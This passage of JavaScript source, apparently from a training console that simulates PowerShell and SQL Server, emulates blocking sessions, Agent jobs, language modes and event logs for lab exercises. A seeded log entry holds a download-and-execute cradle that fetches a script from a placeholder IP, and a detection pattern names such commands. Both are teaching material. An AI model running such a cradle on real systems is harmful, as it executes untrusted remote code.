      return rq.map(function (x) { return row({ session_id: x.spid, status: x.status.toLowerCase(), command: x.cmd, blocking_session_id: x.blk.trim() === '.' ? 0 : Number(x.blk), wait_type: x.spid === 52 ? null : x.cmd === 'UPDATE' ? 'LCK_M_U' : 'LCK_M_S', wait_time_ms: x.spid === 52 ? 0 : Math.round((Date.now() - x.last.getTime())), database: x.db }); });
    }
    if (/^sp_who2?\b|exec sp_who2?\b/.test(ql)) return S3_SESSIONS(st).map(function (x) { return row({ SPID: x.spid, Status: x.status, Login: x.login, HostName: x.host || '  .', BlkBy: x.blk, DBName: x.db, Command: x.cmd, LastBatch: fmtDate(x.last, 'MM/dd HH:mm:ss'), ProgramName: x.prog }); });
    var ib = /inputbuffer\s*\(\s*(\d+)|dm_exec_input_buffer\s*\(\s*(\d+)/i.exec(q);
    if (ib) {
      var ibs = Number(ib[1] || ib[2]), texts = { 64: "BEGIN TRAN; UPDATE dbo.Customers SET CreditLimit = 25000 WHERE CustomerID = 17; -- check before commit", 71: 'UPDATE dbo.Customers SET LastOrder = @p0 WHERE CustomerID = @p1', 73: 'SELECT CustomerID, Name, CreditLimit FROM dbo.Customers WHERE CustomerID = @p0', 75: 'SELECT c.CustomerID, c.Name, SUM(o.Total) FROM dbo.Customers c JOIN dbo.Orders o ON o.CustomerID = c.CustomerID GROUP BY c.CustomerID, c.Name' };
      if (!S3_SESSIONS(st).some(function (x) { return x.spid === ibs; }) || !texts[ibs]) throw new PSError('Invoke-Sqlcmd : Invalid SPID ' + ibs + ' specified.');
      return row({ event_type: 'Language Event', parameters: 0, event_info: texts[ibs] });
    }
    var kl = /^kill (\d+)/i.exec(q);
    if (kl) {
      var ks = Number(kl[1]);
      if (ks === 52) throw new PSError('Invoke-Sqlcmd : Cannot use KILL to kill your own process.');
      if (ks < 51) throw new PSError('Invoke-Sqlcmd : Only user processes can be killed.');
      if (ks === 64 && st.blocker) { st.blocker = false; st.logBackedUpAfterKill = false; say('Session 64 was killed: its open transaction (started ' + fmtDate(st.opened, 'MM/dd HH:mm') + ') is rolled back, and the sessions it blocked carry on.'); return []; }
      if (ks === 71 || ks === 73 || ks === 75) throw new PSError('Invoke-Sqlcmd : (Session ' + ks + ' is a victim, not the cause: it\'s waiting on another session. Killing it loses its work and fixes nothing. Find the head of the chain.)');
      throw new PSError('Invoke-Sqlcmd : Process ID ' + ks + ' is not an active process ID.');
    }
    if (/^backup log/.test(ql)) {
      var blm = /^backup log \[?(\w+)\]?/i.exec(q);
      if (blm && /^labapp$/i.test(blm[1])) { if (!st.blocker) st.logBackedUpAfterKill = true; say("Processed 252146 pages for database 'LabApp', file 'LabApp_log' on file 1."); say('BACKUP LOG successfully processed 252146 pages in 14.502 seconds (135.836 MB/sec).'); return []; }
      throw new PSError('Invoke-Sqlcmd : BACKUP LOG cannot be performed because there is no current database backup, or the database uses the SIMPLE recovery model.');
    }
    if (/database_files/.test(ql)) {
      if (/^labapp$/i.test(db)) return [row({ name: 'LabApp', type_desc: 'ROWS', SizeMB: 1229, MaxSizeMB: -1, growth: '256 MB', is_percent_growth: false }), row({ name: 'LabApp_log', type_desc: 'LOG', SizeMB: 2048, MaxSizeMB: 2048, growth: '10 percent', is_percent_growth: true })];
      return [row({ name: db, type_desc: 'ROWS', SizeMB: 394, MaxSizeMB: -1, growth: '64 MB', is_percent_growth: false }), row({ name: db + '_log', type_desc: 'LOG', SizeMB: 100, MaxSizeMB: -1, growth: '64 MB', is_percent_growth: false })];
    }
    // ---- SQL Agent jobs ----
    var jobs = function () {
      var n = st.loadRan, lr = new Date(Date.now() - 86400000); lr.setHours(2, 0, 0, 0);
      var mr = st.maintRan || (function () { var x = new Date(Date.now() - 34 * 86400000); x.setHours(1, 0, 0, 0); return x; })();
      return [
        { name: 'LabApp - Full backup', enabled: 1, owner: 'sa', last: 'Succeeded', when: st.full.start, steps: [[1, 'Back up LabApp', 'TSQL', 'master', "BACKUP DATABASE [LabApp] TO DISK = N'D:\\Backup\\LabApp\\LabApp_FULL_$(ESCAPE_NONE(DATE)).bak' WITH COMPRESSION, CHECKSUM"]] },
        { name: 'LabApp - Log backup', enabled: 1, owner: 'sa', last: 'Succeeded', when: st.logs[st.logs.length - 1].start, steps: [[1, 'Back up the LabApp log', 'TSQL', 'master', "BACKUP LOG [LabApp] TO DISK = N'D:\\Backup\\LabApp\\LabApp_LOG_$(ESCAPE_NONE(DATE)).trn' WITH COMPRESSION, CHECKSUM"]] },
        { name: 'LabApp - Index maintenance', enabled: st.maintEnabled ? 1 : 0, owner: 'sa', last: 'Succeeded', when: mr, steps: [[1, 'Rebuild or reorganize indexes', 'TSQL', 'LabApp', 'EXEC dbo.LabIndexMaintenance @FragmentationLow = 5, @FragmentationHigh = 30, @MinPages = 1000'], [2, 'Update statistics', 'TSQL', 'LabApp', 'EXEC sp_updatestats']] },
        { name: 'LabReports - Nightly load', enabled: 1, owner: st.jobOwner, last: n ? 'Succeeded' : 'Failed', when: n || lr, notify: st.jobNotify, steps: [[1, 'Load staging data', 'TSQL', st.jobStepDb, 'EXEC dbo.LoadNightly'], [2, 'Back up LabReports', 'TSQL', 'master', "BACKUP DATABASE [LabReports] TO DISK = N'D:\\Backup\\LabReports\\LabReports_FULL.bak' WITH INIT, COMPRESSION, CHECKSUM"]] },
        { name: 'syspolicy_purge_history', enabled: 1, owner: 'sa', last: 'Succeeded', when: new Date(Date.now() - 20 * 3600000), steps: [[1, 'Verify that automation is enabled.', 'TSQL', 'master', 'IF (msdb.dbo.fn_syspolicy_is_automation_enabled() != 1) ...']] }
      ];
    };
    var jobByName = function (n) { var j = jobs().filter(function (x) { return x.name.toLowerCase() === n.toLowerCase(); })[0]; if (!j) throw new PSError("Invoke-Sqlcmd : The specified @job_name ('" + n + "') does not exist."); return j; };
    if (/sysjobsteps/.test(ql)) {
      var jf = /j\.name\s*=\s*n?'([^']+)'/i.exec(q), out2 = [];
      jobs().forEach(function (j) { if (jf && j.name.toLowerCase() !== jf[1].toLowerCase()) return; j.steps.forEach(function (s) { out2.push(row({ JobName: j.name, step_id: s[0], step_name: s[1], subsystem: s[2], database_name: s[3], command: s[4] })); }); });
      return out2;
    }
    if (/sysjobhistory/.test(ql)) {
      var hist = [];
      for (var d = 1; d <= 10; d++) { var ht = new Date(Date.now() - d * 86400000); ht.setHours(2, 0, 0, 0); hist.push(d === 10 ? { job: 'LabReports - Nightly load', when: ht, status: 'Succeeded', msg: 'The job succeeded.  The Job was invoked by Schedule 7 (Nightly 2 AM).  The last step to run was step 2 (Back up LabReports).' } : { job: 'LabReports - Nightly load', when: ht, status: 'Failed', msg: 'Executed as user: LAB\\svc-sqlagent. Cannot open database "LabReports_Stage" requested by the login. The login failed. [SQLSTATE 42000] (Error 4060). The step failed.' }); }
      var mt = new Date(Date.now() - 34 * 86400000); mt.setHours(1, 0, 0, 0);
      hist.push({ job: 'LabApp - Index maintenance', when: mt, status: 'Succeeded', msg: 'The job succeeded.  The Job was invoked by Schedule 4 (Sundays 1 AM).  The last step to run was step 2 (Update statistics).' });
      hist = st.history.concat(hist);
      var hj = /j\.name\s*=\s*n?'([^']+)'/i.exec(q); if (hj) hist = hist.filter(function (h) { return h.job.toLowerCase() === hj[1].toLowerCase(); });
      if (/run_status\s*=\s*0/.test(ql)) hist = hist.filter(function (h) { return h.status === 'Failed'; });
      hist.sort(function (a, c) { return c.when - a.when; });
      return limit(hist.map(function (h) { return row({ JobName: h.job, RunTime: h.when, Status: h.status, Message: h.msg }); }));
    }
    if (/sysjobs/.test(ql)) return jobs().map(function (j) { return row({ name: j.name, enabled: j.enabled, owner: j.owner, LastRunOutcome: j.last, LastRun: j.when, NotifyEmail: j.notify || '' }); });
    if (/sp_update_jobstep/.test(ql)) {
      var jn = /@job_name\s*=\s*n?'([^']+)'/i.exec(q), sd = /@step_id\s*=\s*(\d+)/i.exec(q), dbn = /@database_name\s*=\s*n?'([^']+)'/i.exec(q);
      if (!jn || !sd) throw new PSError('Invoke-Sqlcmd : Procedure or function sp_update_jobstep expects parameters @job_name and @step_id.');
      jobByName(jn[1]);
      if (/nightly load/i.test(jn[1]) && sd[1] === '1' && dbn) { if (!dbRow(dbn[1])) throw new PSError("Invoke-Sqlcmd : The specified @database_name ('" + dbn[1] + "') does not exist."); st.jobStepDb = dbn[1]; }
      return [];
    }
    if (/sp_update_job\b/.test(ql)) {
      var jn2 = /@job_name\s*=\s*n?'([^']+)'/i.exec(q); if (!jn2) throw new PSError('Invoke-Sqlcmd : Procedure or function sp_update_job expects parameter @job_name.');
      jobByName(jn2[1]);
      var en = /@enabled\s*=\s*(\d)/i.exec(q), ow = /@owner_login_name\s*=\s*n?'([^']+)'/i.exec(q), op = /@notify_email_operator_name\s*=\s*n?'([^']+)'/i.exec(q);
      if (en && /index maintenance/i.test(jn2[1])) st.maintEnabled = en[1] === '1';
      if (ow && /nightly load/i.test(jn2[1])) st.jobOwner = ow[1];
      if (op) { if (st.operators.indexOf(op[1].toLowerCase()) < 0) throw new PSError("Invoke-Sqlcmd : The specified @operator_name ('" + op[1] + "') does not exist."); if (/nightly load/i.test(jn2[1])) st.jobNotify = op[1] + ' (on failure)'; }
      return [];
    }
    if (/sp_add_operator/.test(ql)) { var on = /@name\s*=\s*n?'([^']+)'/i.exec(q); if (!on) throw new PSError('Invoke-Sqlcmd : Procedure or function sp_add_operator expects parameter @name.'); if (st.operators.indexOf(on[1].toLowerCase()) < 0) st.operators.push(on[1].toLowerCase()); return []; }
    if (/sysoperators/.test(ql)) return st.operators.map(function (o) { return row({ name: o.replace(/\b\w/g, function (c) { return c.toUpperCase(); }).replace(/^Dba\b/, 'DBA'), enabled: 1, email_address: o.replace(/\s+/g, '-') + '@lab.local' }); });
    if (/sp_start_job/.test(ql)) {
      var jn3 = /@job_name\s*=\s*n?'([^']+)'/i.exec(q) || /sp_start_job\s+n?'([^']+)'/i.exec(q); if (!jn3) throw new PSError('Invoke-Sqlcmd : Procedure or function sp_start_job expects parameter @job_name.');
      var jb = jobByName(jn3[1]), now0 = new Date();
      if (/nightly load/i.test(jb.name)) {
        if (!dbRow(st.jobStepDb)) { st.history.unshift({ job: jb.name, when: now0, status: 'Failed', msg: 'Executed as user: LAB\\svc-sqlagent. Cannot open database "' + st.jobStepDb + '" requested by the login. The login failed. [SQLSTATE 42000] (Error 4060). The step failed.' }); }
        else { st.loadRan = now0; st.history.unshift({ job: jb.name, when: now0, status: 'Succeeded', msg: 'The job succeeded.  The Job was invoked by User LAB\\Test.  The last step to run was step 2 (Back up LabReports).' }); }
      } else if (/index maintenance/i.test(jb.name)) {
        if (!st.maintEnabled) say('Job \'' + jb.name + '\' is disabled, but started anyway because you asked for it. Its schedule still won\'t run it until you enable it.');
        st.maintRan = now0; st.history.unshift({ job: jb.name, when: now0, status: 'Succeeded', msg: 'The job succeeded.  The Job was invoked by User LAB\\Test.  The last step to run was step 2 (Update statistics).' });
      } else st.history.unshift({ job: jb.name, when: now0, status: 'Succeeded', msg: 'The job succeeded.  The Job was invoked by User LAB\\Test.' });
      self.emitText("Job '" + jb.name + "' started successfully.", 'out');
      return [];
    }
    // ---- indexes and statistics ----
    if (/dm_db_index_physical_stats/.test(ql)) {
      var fresh = !!st.maintRan, ix = [['Orders', 'PK_Orders', 87.4, 52040], ['Orders', 'IX_Orders_Customer', 64.2, 9120], ['OrderLines', 'PK_OrderLines', 41.0, 120380], ['OrderLines', 'IX_OrderLines_Product', 12.6, 8210], ['Customers', 'PK_Customers', 3.1, 412], ['Settings', 'PK_Settings', 75.0, 3]];
      (st.manualIx || []).forEach(function (m) { ix.forEach(function (x) { if (x[1].toLowerCase() === m.toLowerCase()) x[2] = 0.4; }); });
      return ix.map(function (x) { return row({ TableName: x[0], IndexName: x[1], avg_fragmentation_in_percent: fresh && x[3] >= 1000 ? Math.round(x[2] / 30 * 10) / 10 : x[2], page_count: x[3] }); });
    }
    if (/sys\.stats|stats_date/.test(ql)) {
      var sd2 = st.maintRan ? st.maintRan : new Date(Date.now() - 34 * 86400000 + 3600000);
      return [['Orders', 'PK_Orders', 412000], ['Orders', 'IX_Orders_Customer', 389000], ['OrderLines', 'PK_OrderLines', 1201000], ['Customers', 'PK_Customers', 4100]].map(function (x) { return row({ TableName: x[0], StatsName: x[1], LastUpdated: (st.statsDone || {})[x[0].toLowerCase()] || sd2, RowsModified: st.maintRan || (st.statsDone || {})[x[0].toLowerCase()] ? 0 : x[2] }); });
    }
    var ai = /^alter index \[?(\w+)\]? on \[?(?:dbo\]?\.\[?)?(\w+)\]? (rebuild|reorganize)/i.exec(q);
    if (ai) { st.manualIx = (st.manualIx || []).concat([ai[1]]); say((ai[3].toLowerCase() === 'rebuild' ? 'Rebuilt' : 'Reorganized') + ' index ' + ai[1] + ' on dbo.' + ai[2] + '.'); return []; }
    var us = /^update statistics \[?(?:dbo\]?\.\[?)?(\w+)\]?/i.exec(q);
    if (us) { st.statsDone = st.statsDone || {}; st.statsDone[us[1].toLowerCase()] = new Date(); return []; }
    return _sqlcmdS3.call(this, b, input, ctx);
  };
  // The log filling up shows in the error log.
  var _sqlLogEntriesS3 = sqlLogEntries;
  sqlLogEntries = function () {
    var L = _sqlLogEntriesS3();
    if (L && L[0]) [[52, 'spid71', "Error: 9002, Severity: 17, State: 2."], [52, 'spid71', "The transaction log for database 'LabApp' is full due to 'ACTIVE_TRANSACTION'."], [18, 'spid71', "Error: 9002, Severity: 17, State: 2."], [18, 'spid71', "The transaction log for database 'LabApp' is full due to 'ACTIVE_TRANSACTION'."]].forEach(function (e) { L[0].push(e); });
    return L;
  };
  var _makeFsS3 = makeFs;
  makeFs = function () {
    var fs = _makeFsS3();
    var mk = function (p) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(1, 9), ctime: daysAgo(300, 9) }; };
    mk('\\\\LAB-SQL01\\D$\\Backup'); mk('\\\\LAB-SQL01\\D$\\Backup\\LabApp'); mk('C:\\Lab\\Notes');
    var mistake = new Date(Date.now() - 3 * 3600000 - 7 * 60000), from = new Date(mistake.getTime() - 4 * 60000), to = new Date(mistake.getTime() + 6 * 60000);
    var hm = function (d) { return fmtDate(d, 'h:mm tt'); };
    fs['c:\\lab\\notes\\inc-open-orders.txt'] = { type: 'file', path: 'C:\\Lab\\Notes\\INC-open-orders.txt', mtime: new Date(Date.now() - 2 * 3600000), ctime: new Date(Date.now() - 2 * 3600000),
      content: ['Incident: open orders missing in LabApp', '', 'Reported by: the LabApp team, ' + hm(new Date(Date.now() - 2.5 * 3600000)) + ' today', '',
        'Someone ran a cleanup script against LabApp today between ' + hm(from) + ' and ' + hm(to) + ' (server time).', 'It was meant to delete test orders, but it deleted every order with Status = \'Open\'.',
        'Shipped orders look fine. New orders since then are fine and must not be lost.', '', 'Ask: get the deleted open orders back. The app team will copy them across from a restored copy.'].join('\r\n') + '\r\n' };
    return fs;
  };


  // =====================================================================
  //  Expert course, Days 6 to 20: logging, language modes, JEA, secrets,
  //  regex helpers, CIM sessions, lists, jobs.
  // =====================================================================
  // ---- generic lists, ArrayList, [regex]::new ----
  function x3List(kind) { var a = []; Object.defineProperty(a, '__list', { value: kind || 'List', enumerable: false }); return a; }
  function x3ReOpts(o) {
    var s = toStr(o || '').toLowerCase(), f = '';
    if (/ignorecase/.test(s)) f += 'i'; if (/multiline/.test(s)) f += 'm'; if (/singleline/.test(s)) f += 's';
    return f;
  }
  function x3Regex(pattern, opts) {
    var src = toStr(pattern).replace(/\(\?<([A-Za-z_]\w*)>/g, '(?<$1>'), flags = x3ReOpts(opts);
    var re; try { re = new RegExp(src, flags); flags = re.flags.replace('g', ''); src = re.source; } catch (e) { throw new PSError('Exception calling ".ctor" with "' + (opts ? 2 : 1) + '" argument(s): "parsing \"' + pattern + '\" - ' + e.message + '"'); }
    return { __type: 'Regex', Pattern: toStr(pattern), Options: opts ? toStr(opts) : 'None', __re: re, __flags: flags };
  }
  function x3Match(m) {
    if (!m) return { __type: 'Match', Success: false, Value: '', Index: 0, Length: 0, Groups: x3Groups(null) };
    return { __type: 'Match', Success: true, Value: m[0], Index: m.index, Length: m[0].length, Groups: x3Groups(m) };
  }
  function x3Groups(m) {
    var g = { __type: 'GroupCollection', __groups: [] };
    if (!m) return g;
    for (var i = 0; i < m.length; i++) g.__groups.push({ __type: 'Group', Name: String(i), Value: m[i] === undefined ? '' : m[i], Success: m[i] !== undefined });
    if (m.groups) Object.keys(m.groups).forEach(function (k) { g.__groups.push({ __type: 'Group', Name: k, Value: m.groups[k] === undefined ? '' : m.groups[k], Success: m.groups[k] !== undefined }); });
    return g;
  }
  var _staticMemberX3 = Session.prototype.staticMember;
  Session.prototype.staticMember = function (type, name) {
    var t = type.toLowerCase().replace(/\s+/g, '').replace(/^system\./, ''), n = name.toLowerCase(), self = this;
    if (/^collections\.generic\.(list|hashset)\[/.test(t) && n === 'new') return { __type: 'StaticMethod', fn: function () { return x3List('List'); } };
    if (t === 'collections.arraylist' && n === 'new') return { __type: 'StaticMethod', fn: function () { return x3List('ArrayList'); } };
    if (t === 'regex' && n === 'new') return { __type: 'StaticMethod', fn: function (p, o) { return x3Regex(p, o); } };
    if (t === 'regex' && (n === 'matches' || n === 'match' || n === 'ismatch' || n === 'replace' || n === 'split' || n === 'escape')) {
      var prev = (function () { try { return _staticMemberX3.call(self, type, name); } catch (e) { return null; } })();
      return { __type: 'StaticMethod', fn: function () {
        var a = Array.prototype.slice.call(arguments);
        if (n === 'escape') return toStr(a[0]).replace(/[.*+?^${}()|[\]\\#\s]/g, function (c) { return c === ' ' ? '\\ ' : '\\' + c; });
        var rx = x3Regex(a[1], n === 'replace' ? a[3] : a[2]);
        return x3RegexCall(rx, n, [a[0]].concat(n === 'replace' ? [a[2]] : []));
      } };
    }
    return _staticMemberX3.call(this, type, name);
  };
  function x3RegexCall(rx, n, args) {
    var s = toStr(args[0]);
    if (n === 'ismatch') return new RegExp(rx.__re.source, rx.__flags).test(s);
    if (n === 'match') return x3Match(new RegExp(rx.__re.source, rx.__flags).exec(s));
    if (n === 'matches') { var out = [], g = new RegExp(rx.__re.source, rx.__flags + 'g'), m; while ((m = g.exec(s))) { out.push(x3Match(m)); if (m[0] === '') g.lastIndex++; } return out; }
    if (n === 'replace') return s.replace(new RegExp(rx.__re.source, rx.__flags + 'g'), toStr(args[1]).replace(/\$\{(\w+)\}/g, '$<$1>'));
    if (n === 'split') return s.split(new RegExp(rx.__re.source, rx.__flags));
    throw new PSError("Method invocation failed because [System.Text.RegularExpressions.Regex] does not contain a method named '" + n + "'.");
  }
  var _callMethodX3 = Session.prototype.callMethod;
  Session.prototype.callMethod = function (e) {
    var isStatic = e.o.t === 'static' || (e.o.t === 'member' && e.o.o.t === 'typelit');
    if (isStatic && this.langMode() === 'ConstrainedLanguage') {
      var tn = (e.o.t === 'static' ? e.o.type : (e.o.o.type + '')).toLowerCase().replace(/^system\./, '');
      if (X3_CLM_OK.indexOf(tn) < 0) throw new PSError('Cannot invoke method. Method invocation is supported only on core types in this language mode.');
    }
    if (!isStatic) {
      var self = this, o = this.evalExpr(e.o), n = e.name.toLowerCase();
      if (o && o.__type === 'Regex') return x3RegexCall(o, n, e.args.map(function (a) { return self.evalExpr(a); }));
      if (o && o.__type === 'GroupCollection') { }
      if (isArr(o) && o.__list) {
        var args = e.args.map(function (a) { return self.evalExpr(a); });
        switch (n) {
          case 'add': o.push(args[0]); return o.__list === 'ArrayList' ? o.length - 1 : null;
          case 'addrange': toArr(args[0]).forEach(function (x) { o.push(x); }); return null;
          case 'insert': o.splice(Number(args[0]), 0, args[1]); return null;
          case 'remove': { var i = -1; for (var k = 0; k < o.length; k++) if (eqVals(o[k], args[0])) { i = k; break; } if (i >= 0) o.splice(i, 1); return o.__list === 'ArrayList' ? null : i >= 0; }
          case 'removeat': o.splice(Number(args[0]), 1); return null;
          case 'contains': return o.some(function (x) { return eqVals(x, args[0]); });
          case 'indexof': for (var j = 0; j < o.length; j++) if (eqVals(o[j], args[0])) return j; return -1;
          case 'clear': o.length = 0; return null;
          case 'toarray': return o.slice();
          case 'sort': o.sort(cmpVals); return null;
          case 'reverse': o.reverse(); return null;
        }
      }
    }
    return _callMethodX3.call(this, e);
  };
  var X3_CLM_OK = ['math', 'string', 'int', 'int32', 'int64', 'long', 'double', 'decimal', 'bool', 'boolean', 'char', 'byte', 'datetime', 'timespan', 'regex', 'guid', 'version', 'uri', 'ipaddress', 'convert', 'array', 'hashtable', 'collections.hashtable', 'collections.arraylist', 'text.regularexpressions.regex', 'security.securestring', 'management.automation.pscredential', 'xml', 'datetimeoffset'];
  // Group collections can be indexed by number or name: $m.Groups['name'].Value
  var _getPropX3 = getProp;
  var _newObjX3 = COMMANDS['new-object'].impl;
  COMMANDS['new-object'].impl = function (b, input, ctx) {
    var t = toStr(b.get('TypeName', 0)).toLowerCase().replace(/\s+/g, '').replace(/^system\./, '');
    if (b.has('ComObject') && this.langMode() === 'ConstrainedLanguage') throw new PSError('New-Object : Cannot create type. Only core types are supported in this language mode.');
    if (/^collections\.generic\.(list|hashset)\[/.test(t)) return [x3List('List')];
    if (t === 'collections.arraylist') return [x3List('ArrayList')];
    if (this.langMode() === 'ConstrainedLanguage' && X3_CLM_OK.indexOf(t) < 0 && !/psobject|pscustomobject/.test(t)) throw new PSError('New-Object : Cannot create type. Only core types are supported in this language mode.');
    if (t === 'net.webclient') return { __type: 'WebClient', Encoding: 'System.Text.UTF8Encoding' };
    return _newObjX3.call(this, b, input, ctx);
  };

  // ---- language mode ----
  Session.prototype.langMode = function () { return this._lang || 'FullLanguage'; };
  var _getVarX3 = Session.prototype.getVar;
  Session.prototype.getVar = function (name) {
    if (/^executioncontext$/i.test(name)) {
      var self = this;
      if (!this._execCtx) {
        var ss = { __type: 'SessionState' };
        Object.defineProperty(ss, 'LanguageMode', { enumerable: true, get: function () { return self.langMode(); }, set: function (v) {
          var nv = toStr(v), ok = ['FullLanguage', 'ConstrainedLanguage', 'RestrictedLanguage', 'NoLanguage'].filter(function (m) { return m.toLowerCase() === nv.toLowerCase(); })[0];
          if (!ok) throw new PSError('Cannot convert value "' + nv + '" to type "System.Management.Automation.PSLanguageMode". Use FullLanguage, ConstrainedLanguage, RestrictedLanguage or NoLanguage.');
          if (self.langMode() !== 'FullLanguage' && ok === 'FullLanguage') throw new PSError('Cannot set property. Property setting is supported only on core types in this language mode.');
          self._lang = ok;
        } });
        this._execCtx = { __type: 'EngineIntrinsics', SessionState: ss, Host: null };
      }
      return this._execCtx;
    }
    return _getVarX3.call(this, name);
  };
  var _addTypeX3 = COMMANDS['add-type'] && COMMANDS['add-type'].impl;
  def('Add-Type', 'Adds a .NET class from C# code or loads an assembly, so PowerShell can use it.', function (b, input, ctx) {
    if (this.langMode() === 'ConstrainedLanguage') throw new PSError('Add-Type : Cannot add type. Definition of new types is not supported in this language mode.');
    if (b.has('AssemblyName')) { var an = toStr(b.get('AssemblyName')); if (/windows\.forms|presentationframework|system\.drawing/i.test(an)) { this._assemblies = (this._assemblies || []).concat([an]); return []; } }
    if (_addTypeX3) return _addTypeX3.call(this, b, input, ctx);
    throw new PSError('Add-Type works in real PowerShell, but compiling C# isn\'t possible in this practice console. Try it on your lab machine.', 'unsupported');
  });

  // ---- PowerShell's own logging: script block logging to the Operational log ----
  var X3_SBL = 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging';
  Session.prototype.sblOn = function () {
    var k = this.regGet(X3_SBL);
    if (!k || !k.values) return false;
    var v = k.values.filter(function (x) { return toStr(x[0]).toLowerCase() === 'enablescriptblocklogging'; })[0];
    return !!v && Number(v[1]) === 1;
  };
  function x3Guid(n) { var h = ('00000000' + (n * 2654435761 >>> 0).toString(16)).slice(-8); return h + '-5c1e-4b7a-9d2f-' + ('000000000000' + (n * 40503 >>> 0).toString(16)).slice(-12); }
  var X3_SUSPICIOUS = /invoke-expression|\biex\b|downloadstring|frombase64string|-encodedcommand|net\.webclient|amsiutils|virtualalloc/i;
  var _runX3 = Session.prototype.run;
  Session.prototype.run = function (code) {
    var text = String(code || '');
    if (text.trim() && !this._inJob) {
      var on = false; try { on = this.sblOn(); } catch (e) { on = false; }
      if (on || X3_SUSPICIOUS.test(text)) {
        this._psOp = this._psOp || [];
        this._psOp.push({ time: new Date(), level: on && !X3_SUSPICIOUS.test(text) ? 'Verbose' : 'Warning', id: 4104, msg: 'Creating Scriptblock text (1 of 1):\r\n' + text.replace(/\s+$/, '') + '\r\n\r\nScriptBlock ID: ' + x3Guid(this._psOp.length + 7) + '\r\nPath: ', user: 'LAB\\' + this.user });
      }
    }
    return _runX3.call(this, code);
  };
  function x3OpSeed() {
    var t = function (m) { return new Date(Date.now() - m * 60000); };
    return [
      { time: t(2 * 1440 + 312), level: 'Warning', id: 4104, user: 'LAB\\svc-deploy', msg: 'Creating Scriptblock text (1 of 1):\r\nIEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.23/update.ps1\')\r\n\r\nScriptBlock ID: 3f1d2a77-5c1e-4b7a-9d2f-0000000a11ce\r\nPath: ' },
      { time: t(2 * 1440 + 313), level: 'Information', id: 40962, user: 'LAB\\svc-deploy', msg: 'PowerShell console is ready for user input' },
      { time: t(2 * 1440 + 314), level: 'Information', id: 40961, user: 'LAB\\svc-deploy', msg: 'PowerShell console is starting up' }
    ];
  }
  var _winEvX3 = COMMANDS['get-winevent'].impl;
  COMMANDS['get-winevent'].impl = function (b, input, ctx) {
    var fh = b.get('FilterHashtable'), logs, self = this;
    if (b.has('ListLog')) { var r0 = _winEvX3.call(this, b, input, ctx); return toArr(r0).concat([{ __type: 'PSCustomObject', LogMode: 'Circular', MaximumSizeInBytes: 15728640, RecordCount: 2031, LogName: 'Microsoft-Windows-PowerShell/Operational' }]); }
    if (fh && fh.__hash) logs = toArr(fh.__data.logname || []).map(toStr); else logs = toArr(b.get('LogName', 0) || []).map(toStr);
    if (!logs.some(function (l) { return /^microsoft-windows-powershell\/operational$/i.test(l); })) return _winEvX3.call(this, b, input, ctx);
    var ev = x3OpSeed().concat(this._psOp || []);
    if (fh && fh.__hash) {
      if (fh.__data.id !== undefined) { var ids = toArr(fh.__data.id).map(Number); ev = ev.filter(function (e) { return ids.indexOf(e.id) >= 0; }); }
      if (fh.__data.level !== undefined) { var lv = toArr(fh.__data.level).map(Number), map = { Critical: 1, Error: 2, Warning: 3, Information: 4, Verbose: 5 }; ev = ev.filter(function (e) { return lv.indexOf(map[e.level]) >= 0; }); }
      if (fh.__data.starttime !== undefined) ev = ev.filter(function (e) { return e.time >= fh.__data.starttime; });
    }
    ev.sort(function (a, c) { return c.time - a.time; });
    var out = ev.map(function (e, i) { return { __type: 'EventRecord', TimeCreated: e.time, Id: e.id, LevelDisplayName: e.level, Level: ({ Warning: 3, Information: 4, Verbose: 5 })[e.level], ProviderName: 'Microsoft-Windows-PowerShell', Message: e.msg, LogName: 'Microsoft-Windows-PowerShell/Operational', MachineName: curHost(self).toLowerCase() + '.lab.local', UserId: e.user, RecordId: 2031 - i }; });
    if (b.has('MaxEvents')) out = out.slice(0, Number(b.get('MaxEvents')));
    if (!out.length) { this.nonTerm('Get-WinEvent : No events were found that match the specified selection criteria.', ctxFor(b)); return []; }
    return out;
  };

  // ---- secrets: a plain string secret comes back as itself ----
  var _getSecretX3 = COMMANDS['get-secret'].impl;
  COMMANDS['get-secret'].impl = function (b, input, ctx) {
    var n = toStr(b.get('Name', 0)), s = this.vault()[n.toLowerCase()];
    if (s && s.Type === 'String') return s.value;
    return _getSecretX3.call(this, b, input, ctx);
  };

  // ---- Select-String -AllMatches and -Context ----
  var _selStrX3 = COMMANDS['select-string'].impl;
  COMMANDS['select-string'].impl = function (b, input, ctx) {
    var res = _selStrX3.call(this, b, input, ctx), self = this;
    if (!b.has('AllMatches') && !b.has('Context')) return res;
    var pat = toArr(b.get('Pattern', 0)).map(toStr).join('|'), flags = b.sw('CaseSensitive') ? 'g' : 'gi';
    var ctxv = b.has('Context') ? toArr(b.get('Context')).map(Number) : null, pre = ctxv ? ctxv[0] : 0, post = ctxv ? (ctxv.length > 1 ? ctxv[1] : ctxv[0]) : 0;
    toArr(res).forEach(function (r) {
      if (!r || r.__type !== 'MatchInfo') return;
      if (b.sw('AllMatches')) { var g = new RegExp(pat, flags), m, all = []; while ((m = g.exec(r.Line))) { all.push({ __type: 'PSCustomObject', Value: m[0], Index: m.index, Length: m[0].length, Groups: m.map(function (x, gi) { return { __type: 'PSCustomObject', Value: x === undefined ? '' : x, Name: String(gi) }; }) }); if (m[0] === '') g.lastIndex++; } r.Matches = all; }
      if (ctxv && r.Path) {
        var nd = self.node(r.Path), lines = nd ? (nd.content || '').replace(/\r\n/g, '\n').split('\n') : [], i = r.LineNumber - 1;
        var before = lines.slice(Math.max(0, i - pre), i), after = lines.slice(i + 1, i + 1 + post);
        r.Context = { __type: 'PSCustomObject', PreContext: before, PostContext: after };
        r.__line = before.map(function (l, bi) { return '  ' + r.Filename + ':' + (r.LineNumber - before.length + bi) + ':' + l; }).concat(['> ' + r.Filename + ':' + r.LineNumber + ':' + r.Line]).concat(after.map(function (l, ai) { return '  ' + r.Filename + ':' + (r.LineNumber + 1 + ai) + ':' + l; })).join('\n');
      }
    });
    return res;
  };

  // ---- jobs: run at once, collect later ----
  Session.prototype.jobs = function () { return this._jobs || (this._jobs = []); };
  function x3RunJob(session, sb, argList, name) {
